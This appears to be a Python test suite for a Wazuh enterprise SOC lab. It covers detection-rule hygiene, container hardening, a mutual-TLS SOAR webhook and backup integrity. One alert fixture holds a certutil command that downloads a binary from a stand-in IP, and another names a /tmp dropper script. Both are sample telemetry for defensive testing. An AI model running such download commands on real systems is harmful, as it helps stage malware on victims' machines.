import hashlib
import importlib.util
from http.server import ThreadingHTTPServer
import json
import os
from pathlib import Path
import re
import shutil
import ssl
import subprocess
import sys
import tempfile
import threading
import unittest
import urllib.error
import urllib.request
import xml.etree.ElementTree as ET


LAB_DIR = Path(__file__).resolve().parents[1]
WAZUH_LABS_DIR = LAB_DIR.parent / "Wazuh-labs"
SOC_STACK_DIR = LAB_DIR.parent / "soc-stack-lab"


def _load_module(name, path):
    spec = importlib.util.spec_from_file_location(name, str(path))
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


class TestEnterpriseRulesAndRepoHygiene(unittest.TestCase):
    def test_zero_rule_id_collisions_and_tuning_rules(self):
        seen_ids = {}
        sources = [
            (WAZUH_LABS_DIR / "intermediate-lab" / "wazuh" / "rules" / "intermediate_rules.xml", True),
            (WAZUH_LABS_DIR / "advanced-lab" / "wazuh" / "rules" / "advanced_rules.xml", True),
            (SOC_STACK_DIR / "wazuh" / "rules" / "local_rules.xml", False),
            (LAB_DIR / "wazuh" / "rules" / "enterprise_rules.xml", True),
        ]
        ent_levels = {}
        for rule_file, require_mitre in sources:
            root = ET.fromstring(f"<root>{rule_file.read_text(encoding='utf-8')}</root>")
            rules = root.findall(".//rule")
            self.assertGreater(len(rules), 0, f"No rules in {rule_file}")
            for rule in rules:
                rid = rule.attrib.get("id")
                self.assertTrue(rid and rid.isdigit(), f"Invalid id {rid} in {rule_file}")
                self.assertNotIn(rid, seen_ids, f"Rule ID collision {rid}: {seen_ids.get(rid)} vs {rule_file}")
                seen_ids[rid] = str(rule_file)
                level = int(rule.attrib.get("level", "-1"))
                self.assertTrue(0 <= level <= 15, f"Out-of-range level {level} on {rid}")
                if rule_file.name == "enterprise_rules.xml":
                    ent_levels[rid] = level
                desc = rule.findtext("description")
                self.assertTrue(desc and desc.strip(), f"Missing description on {rid}")
                if require_mitre and level > 0:
                    mitre_ids = [el.text.strip() for el in rule.findall("./mitre/id") if el.text]
                    self.assertGreater(len(mitre_ids), 0, f"Missing MITRE ID on rule {rid}")
                for pattern_el in (*rule.findall("./field"), *rule.findall("./regex")):
                    if pattern_el.attrib.get("type") == "pcre2" and pattern_el.text:
                        re.compile(pattern_el.text)
                if "frequency" in rule.attrib or "timeframe" in rule.attrib:
                    has_matched = (
                        rule.find("if_matched_sid") is not None
                        or rule.find("if_matched_group") is not None
                    )
                    self.assertTrue(
                        has_matched,
                        f"Rule {rid} in {rule_file} uses frequency/timeframe without if_matched_sid/if_matched_group",
                    )

        # Ensure false-positive suppression rules (level=0) exist across Linux, Windows, and macOS
        # and rule 100409 never suppresses volatile script detection rule 100403.
        for suppress_id in ("100409", "100429", "100439"):
            self.assertEqual(ent_levels.get(suppress_id), 0, f"Missing level=0 tuning rule {suppress_id}")
        ent_root = ET.fromstring(f"<root>{(LAB_DIR / 'wazuh' / 'rules' / 'enterprise_rules.xml').read_text(encoding='utf-8')}</root>")
        rule_100409 = ent_root.find(".//rule[@id='100409']")
        self.assertIsNotNone(rule_100409)
        self.assertNotIn("100403", rule_100409.findtext("if_sid") or "")

    def test_root_readme_markdown_links(self):
        root_md = LAB_DIR.parent / "README.md"
        text = root_md.read_text(encoding="utf-8")
        for target in re.findall(r"\[[^\]]+\]\(([^)#]+)", text):
            if target.startswith(("http://", "https://", "mailto:")):
                continue
            self.assertTrue((root_md.parent / target).resolve().exists(), f"Broken link {target} in {root_md}")

    def test_benign_ioc_hash_matches_cdb_list(self):
        payload = "# Wazuh enterprise lab benign IOC test payload\n"
        digest = hashlib.sha256(payload.encode("utf-8")).hexdigest()
        cdb = (LAB_DIR / "wazuh" / "lists" / "ioc-hashes").read_text(encoding="utf-8")
        self.assertIn(digest, cdb)

    def test_compose_hardening_and_segmentation(self):
        text = (LAB_DIR / "docker-compose.yml").read_text(encoding="utf-8")
        try:
            import yaml

            data = yaml.safe_load(text)
            soar = data["services"]["ent-soar"]
            redteam = data["services"]["ent-redteam"]
            target = data["services"]["ent-target"]
            self.assertEqual(soar["networks"], ["enterprise-siem-internal"])
            self.assertEqual(redteam["networks"], ["single-node_default"])
            self.assertEqual(target["networks"], ["single-node_default"])
            for svc in (soar, redteam):
                self.assertEqual(svc["cap_drop"], ["ALL"])
                self.assertIn("no-new-privileges:true", svc["security_opt"])
                self.assertTrue(svc["read_only"])
                self.assertIn("pids_limit", svc)
                self.assertEqual(svc["mem_limit"], svc["memswap_limit"])
                self.assertEqual(svc["logging"]["driver"], "json-file")
            self.assertEqual(target["logging"]["driver"], "json-file")
            self.assertTrue(data["networks"]["enterprise-siem-internal"]["external"])
        except ImportError:
            self.assertIn("enterprise-siem-internal", text)
            self.assertIn("no-new-privileges:true", text)
            self.assertIn("read_only: true", text)


class TestEnterpriseObservablesAndMTLS(unittest.TestCase):
    def test_auditd_and_windows_observable_normalization(self):
        webhook = _load_module("ent_webhook", LAB_DIR / "wazuh" / "integrations" / "custom-mtls-webhook.py")
        audit_alert = {
            "id": "1700000100.1",
            "rule": {"id": "100400", "level": 10, "description": "auditd volatile exec", "mitre": {"id": ["T1059.004"]}},
            "agent": {"id": "001", "name": "wazuh-ent-target", "ip": "172.18.0.10"},
            "data": {
                "audit": {
                    "key": "volatile_exec",
                    "exe": "/tmp/dropper.sh",
                    "execve": {"a0": "/bin/sh", "a1": "/tmp/dropper.sh"},
                }
            },
        }
        out = webhook.build_payload(audit_alert)
        self.assertEqual(out["observables"]["path"], "/tmp/dropper.sh")
        self.assertEqual(out["observables"]["audit_key"], "volatile_exec")
        self.assertEqual(out["observables"]["command_line"], "/bin/sh /tmp/dropper.sh")

        win_alert = {
            "id": "1700000100.2",
            "rule": {"id": "100425", "level": 12, "description": "Sysmon IOC"},
            "agent": {"id": "002", "name": "corp-win11"},
            "data": {
                "win": {
                    "eventdata": {
                        "image": r"C:\Windows\System32\certutil.exe",
                        "commandLine": "certutil.exe -urlcache -f http://198.51.100.42/a.bin",
                        "sourceIp": "10.10.20.5",
                        "destinationIp": "198.51.100.42",
                        "hashes": "SHA256=DEADBEEF,MD5=CAFEBABE",
                    }
                }
            },
        }
        w_out = webhook.build_payload(win_alert)
        self.assertEqual(w_out["severity"], "critical")
        self.assertEqual(w_out["observables"]["ips"], ["10.10.20.5", "198.51.100.42"])
        self.assertEqual(w_out["observables"]["hashes"]["sha256_after"], "DEADBEEF")

    def test_mtls_end_to_end_auth_headers_rate_limit_and_rotation(self):
        soar = _load_module("ent_soar", LAB_DIR / "soar-webhook" / "server.py")
        webhook = _load_module("ent_webhook_cli", LAB_DIR / "wazuh" / "integrations" / "custom-mtls-webhook.py")

        with tempfile.TemporaryDirectory() as td:
            tpath = Path(td)
            ca_key, ca_crt = tpath / "ca.key", tpath / "ca.crt"
            srv_key, srv_csr, srv_crt = tpath / "srv.key", tpath / "srv.csr", tpath / "srv.crt"
            cli_key, cli_csr, cli_crt = tpath / "cli.key", tpath / "cli.csr", tpath / "cli.crt"
            rogue_key, rogue_crt = tpath / "rogue.key", tpath / "rogue.crt"
            ca_ext, srv_ext, cli_ext = tpath / "ca.ext", tpath / "srv.ext", tpath / "cli.ext"
            ca_ext.write_text(
                "[req]\ndistinguished_name=dn\nx509_extensions=v3_ca\nprompt=no\n"
                "[dn]\nCN=Test-CA\n[v3_ca]\nsubjectKeyIdentifier=hash\n"
                "authorityKeyIdentifier=keyid:always,issuer\nbasicConstraints=critical,CA:TRUE\n"
                "keyUsage=critical,digitalSignature,cRLSign,keyCertSign\n"
            )
            srv_ext.write_text(
                "basicConstraints=critical,CA:FALSE\nsubjectKeyIdentifier=hash\n"
                "authorityKeyIdentifier=keyid,issuer\nkeyUsage=critical,digitalSignature,keyEncipherment\n"
                "extendedKeyUsage=serverAuth\nsubjectAltName=DNS:localhost,IP:127.0.0.1\n"
            )
            cli_ext.write_text(
                "basicConstraints=critical,CA:FALSE\nsubjectKeyIdentifier=hash\n"
                "authorityKeyIdentifier=keyid,issuer\nkeyUsage=critical,digitalSignature\n"
                "extendedKeyUsage=clientAuth\n"
            )

            subprocess.run(["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-days", "2",
                            "-config", str(ca_ext), "-keyout", str(ca_key), "-out", str(ca_crt)], check=True, capture_output=True)
            subprocess.run(["openssl", "req", "-newkey", "rsa:2048", "-nodes", "-subj", "/CN=localhost",
                            "-keyout", str(srv_key), "-out", str(srv_csr)], check=True, capture_output=True)
            subprocess.run(["openssl", "x509", "-req", "-in", str(srv_csr), "-CA", str(ca_crt), "-CAkey", str(ca_key),
                            "-CAcreateserial", "-out", str(srv_crt), "-days", "2", "-extfile", str(srv_ext)], check=True, capture_output=True)
            subprocess.run(["openssl", "req", "-newkey", "rsa:2048", "-nodes", "-subj", "/CN=wazuh.manager",
                            "-keyout", str(cli_key), "-out", str(cli_csr)], check=True, capture_output=True)
            subprocess.run(["openssl", "x509", "-req", "-in", str(cli_csr), "-CA", str(ca_crt), "-CAkey", str(ca_key),
                            "-CAcreateserial", "-out", str(cli_crt), "-days", "2", "-extfile", str(cli_ext)], check=True, capture_output=True)
            subprocess.run(["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-days", "2",
                            "-subj", "/CN=Rogue-CA", "-keyout", str(rogue_key), "-out", str(rogue_crt)], check=True, capture_output=True)

            token_file = tpath / "soar_token"
            token_file.write_text("ent-secret-token-value\n", encoding="utf-8")
            log_file = tpath / "webhooks.jsonl"
            soar.LOG_PATH = log_file
            soar.TOKEN = soar.load_token(str(token_file))
            soar.MAX_LOG_BYTES = 260
            soar.RATE_LIMIT_MAX_REQ = 5

            server = ThreadingHTTPServer(("127.0.0.1", 0), soar.Handler)
            server.socket = soar.create_mtls_context(str(srv_crt), str(srv_key), str(ca_crt)).wrap_socket(
                server.socket, server_side=True
            )
            port = server.server_address[1]
            thread = threading.Thread(target=server.serve_forever, daemon=True)
            thread.start()

            old_env = {k: os.environ.get(k) for k in ("SOAR_TOKEN_FILE", "SOAR_CA_CERT", "SOAR_CLIENT_CERT", "SOAR_CLIENT_KEY", "NO_PROXY")}
            old_argv = sys.argv
            try:
                base = f"https://127.0.0.1:{port}"
                # 1. Missing client cert fails TLS handshake
                no_cert_ctx = ssl.create_default_context(cafile=str(ca_crt))
                no_cert_opener = urllib.request.build_opener(
                    urllib.request.ProxyHandler({}),
                    urllib.request.HTTPSHandler(context=no_cert_ctx),
                )
                with self.assertRaises((urllib.error.URLError, ssl.SSLError, OSError)):
                    no_cert_opener.open(f"{base}/health", timeout=2)

                # 2. Rogue client cert fails TLS handshake
                rogue_ctx = ssl.create_default_context(cafile=str(ca_crt))
                rogue_ctx.load_cert_chain(certfile=str(rogue_crt), keyfile=str(rogue_key))
                rogue_opener = urllib.request.build_opener(
                    urllib.request.ProxyHandler({}),
                    urllib.request.HTTPSHandler(context=rogue_ctx),
                )
                with self.assertRaises((urllib.error.URLError, ssl.SSLError, OSError)):
                    rogue_opener.open(f"{base}/health", timeout=2)

                # 3. Valid mTLS client cert checks headers, 401, 415, 404
                mtls_ctx = ssl.create_default_context(cafile=str(ca_crt))
                mtls_ctx.load_cert_chain(certfile=str(cli_crt), keyfile=str(cli_key))
                opener = urllib.request.build_opener(
                    urllib.request.ProxyHandler({}),
                    urllib.request.HTTPSHandler(context=mtls_ctx),
                )
                with opener.open(f"{base}/health", timeout=3) as resp:
                    self.assertEqual(resp.status, 200)
                    self.assertIn("max-age=", resp.headers.get("Strict-Transport-Security", ""))
                    self.assertEqual(resp.headers.get("X-Content-Type-Options"), "nosniff")

                for path, headers, body, expected_code in (
                    ("/bad", {}, b"{}", 404),
                    ("/alerts", {"Authorization": "Bearer wrong", "Content-Type": "application/json"}, b"{}", 401),
                    ("/alerts", {"Authorization": "Bearer ent-secret-token-value", "Content-Type": "text/plain"}, b"{}", 415),
                ):
                    req = urllib.request.Request(f"{base}{path}", data=body, headers=headers, method="POST")
                    with self.assertRaises(urllib.error.HTTPError) as ctx:
                        opener.open(req, timeout=3)
                    self.assertEqual(ctx.exception.code, expected_code)
                    ctx.exception.close()

                # 4. custom-mtls-webhook CLI roundtrip using secret file + rotation + rate limit (req #5 passes, #6 -> 429)
                os.environ["SOAR_TOKEN_FILE"] = str(token_file)
                os.environ["SOAR_CA_CERT"] = str(ca_crt)
                os.environ["SOAR_CLIENT_CERT"] = str(cli_crt)
                os.environ["SOAR_CLIENT_KEY"] = str(cli_key)
                os.environ["NO_PROXY"] = "127.0.0.1"
                alert_path = tpath / "alert.json"
                alert_path.write_text(
                    json.dumps({"id": "1700000100.9", "rule": {"id": "100404", "level": 14}, "agent": {"name": "ent"}}),
                    encoding="utf-8",
                )
                sys.argv = ["custom-mtls-webhook.py", str(alert_path), "read-from-secret-file", f"{base}/alerts"]
                webhook.main()
                webhook.main()
                self.assertTrue(log_file.exists())
                self.assertTrue(Path(f"{log_file}.1").exists(), "Expected rotated JSONL file")

                # Trigger 429 rate-limit response on next unscoped POST
                req_ok = urllib.request.Request(
                    f"{base}/alerts",
                    data=b'{"id":"rate"}',
                    headers={"Authorization": "Bearer ent-secret-token-value", "Content-Type": "application/json"},
                    method="POST",
                )
                with opener.open(req_ok, timeout=3) as resp:
                    self.assertEqual(resp.status, 202)
                with self.assertRaises(urllib.error.HTTPError) as rate_ctx:
                    opener.open(req_ok, timeout=3)
                self.assertEqual(rate_ctx.exception.code, 429)
                rate_ctx.exception.close()

                # Per-agent isolation: noisy agent 001 hitting 429 must not starve agent 002
                soar._REQUEST_LOG.clear()
                noisy_req = urllib.request.Request(
                    f"{base}/alerts",
                    data=b'{"id":"noisy","agent":{"id":"001"}}',
                    headers={"Authorization": "Bearer ent-secret-token-value", "Content-Type": "application/json"},
                    method="POST",
                )
                for _ in range(5):
                    with opener.open(noisy_req, timeout=3) as resp:
                        self.assertEqual(resp.status, 202)
                with self.assertRaises(urllib.error.HTTPError) as noisy_rate_ctx:
                    opener.open(noisy_req, timeout=3)
                self.assertEqual(noisy_rate_ctx.exception.code, 429)
                noisy_rate_ctx.exception.close()

                healthy_req = urllib.request.Request(
                    f"{base}/alerts",
                    data=b'{"id":"healthy","agent":{"id":"002"}}',
                    headers={"Authorization": "Bearer ent-secret-token-value", "Content-Type": "application/json"},
                    method="POST",
                )
                with opener.open(healthy_req, timeout=3) as resp:
                    self.assertEqual(resp.status, 202)
            finally:
                sys.argv = old_argv
                for k, v in old_env.items():
                    if v is None:
                        os.environ.pop(k, None)
                    else:
                        os.environ[k] = v
                server.shutdown()
                server.server_close()


class TestBackupAndRestoreIntegrity(unittest.TestCase):
    def test_backup_and_restore_rejects_tampering(self):
        with tempfile.TemporaryDirectory() as td:
            root = Path(td) / "lab"
            shutil.copytree(LAB_DIR / "scripts", root / "scripts")
            shutil.copytree(LAB_DIR / "wazuh", root / "wazuh")
            (root / ".env").write_text("WAZUH_VERSION=v4.14.7\n", encoding="utf-8")
            (root / "secrets").mkdir()
            (root / "secrets" / "soar_token").write_text("secret123\n", encoding="utf-8")

            subprocess.run(["bash", "scripts/backup.sh"], cwd=root, check=True, capture_output=True)
            archives = list((root / "backups").glob("enterprise-soc-backup-*.tar.gz"))
            self.assertEqual(len(archives), 1)
            arch = archives[0]
            manifest = Path(f"{arch}.sha256")
            self.assertTrue(manifest.is_file())

            # Remove secret and verify restore succeeds cleanly when SHA-256 matches
            (root / "secrets" / "soar_token").unlink()
            subprocess.run(["bash", "scripts/restore.sh", str(arch)], cwd=root, check=True, capture_output=True)
            self.assertEqual((root / "secrets" / "soar_token").read_text(encoding="utf-8"), "secret123\n")

            # Corrupt 1 byte in archive and assert restore fails closed
            raw = bytearray(arch.read_bytes())
            raw[0] ^= 0xFF
            arch.write_bytes(bytes(raw))
            bad = subprocess.run(["bash", "scripts/restore.sh", str(arch)], cwd=root, capture_output=True, text=True)
            self.assertNotEqual(bad.returncode, 0)
            self.assertIn("mismatch", bad.stderr.lower())

    def test_target_dockerfile_and_bootstrap_hardening(self):
        df = (LAB_DIR / "target" / "Dockerfile").read_text(encoding="utf-8")
        bs = (LAB_DIR / "target" / "scripts" / "bootstrap.sh").read_text(encoding="utf-8")
        self.assertIn("@sha256:", df)
        self.assertIn("chmod ug-s", df)
        self.assertIn("pgrep -x nginx", df)
        self.assertIn("sshd -t", bs)
        self.assertIn("rm -f /tmp/wazuh-ent-target-ready", bs)


if __name__ == "__main__":
    unittest.main()
